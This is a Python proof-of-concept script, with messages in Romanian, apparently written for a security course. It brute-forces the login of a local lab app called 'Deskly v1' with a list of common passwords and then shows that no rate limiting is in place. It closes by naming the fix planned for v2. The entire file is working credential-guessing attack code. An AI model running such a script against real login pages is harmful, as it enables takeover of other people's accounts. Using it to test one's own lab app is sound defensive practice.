import requests
import time
import argparse
COMMON_PASSWORDS = [
    "123456", "password", "admin", "12345678", "qwerty",
    "abc123", "111111", "letmein", "monkey", "1234",
    "parola", "test", "1", "pass", "deskly123",
    "Admin1!", "secret", "dragon", "master", "hello"
]


def brute_force(target: str, email: str, delay: float = 0.1):
    login_url = f"{target}/login"
    print(f"\n{'='*60}")
    print(f"[PoC] Brute Force Attack – Deskly v1")
    print(f"[PoC] Target:  {login_url}")
    print(f"[PoC] Email:   {email}")
    print(f"[PoC] Parole:  {len(COMMON_PASSWORDS)}")
    print(f"{'='*60}\n")

    session = requests.Session()

    for i, password in enumerate(COMMON_PASSWORDS, 1):
        try:
            resp = session.post(
                login_url,
                data={"email": email, "password": password},
                allow_redirects=False,
                timeout=5
            )
            if resp.status_code == 302 and "dashboard" in resp.headers.get("Location", ""):
                print(f"[✓] PAROLĂ GĂSITĂ! Tentativa #{i}: '{password}'")
                print(f"    → Autentificat ca: {email}")
                return password
            else:
                print(f"[✗] Tentativa #{i:2d}: '{password}' – eșuat")

            time.sleep(delay)

        except requests.ConnectionError:
            print(f"[!] Conexiune refuzată. Verificați că v1 rulează pe {target}")
            return None

    print(f"\n[!] Parola nu a fost găsită în lista de {len(COMMON_PASSWORDS)} parole.")
    return None


def test_rate_limiting(target: str, email: str):
    login_url = f"{target}/login"
    print(f"\n[PoC] Test rate limiting: 20 requests rapide...")

    session = requests.Session()
    start = time.time()
    blocked = False

    for i in range(20):
        resp = session.post(
            login_url,
            data={"email": email, "password": "wrong_password"},
            allow_redirects=False,
            timeout=5
        )
        if resp.status_code == 429:
            print(f"[✓] Rate limiting activ! Blocat la tentativa #{i+1}")
            blocked = True
            break
        else:
            print(f"  Request #{i+1:2d} → Status: {resp.status_code}")

    elapsed = time.time() - start
    if not blocked:
        print(f"\n[✗] NICIUN RATE LIMITING! 20 requests trimise în {elapsed:.2f}s fără blocare.")
        print(f"    → Vulnerabilitate confirmată: atacatorul poate face mii de încercări/minut.")
    return not blocked


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PoC Brute Force – Deskly v1")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="URL aplicație")
    parser.add_argument("--email", default="admin@deskly.com", help="Email țintă")
    args = parser.parse_args()

    print("\n[!] ATENȚIE: Script creat exclusiv pentru scopuri educaționale (ethical hacking).")
    print("[!] Rulați DOAR pe medii de laborator cu acordul dvs.\n")

    # Test 1: Brute force
    found = brute_force(args.target, args.email)

    # Test 2: Rate limiting
    print("\n" + "="*60)
    test_rate_limiting(args.target, args.email)

    print("\n[→] Concluzie: v1 NU are rate limiting. Un atacator poate testa mii de parole.")
    print("[→] Fix în v2: @limiter.limit('10 per minute') + blocare cont după 5 încercări.")
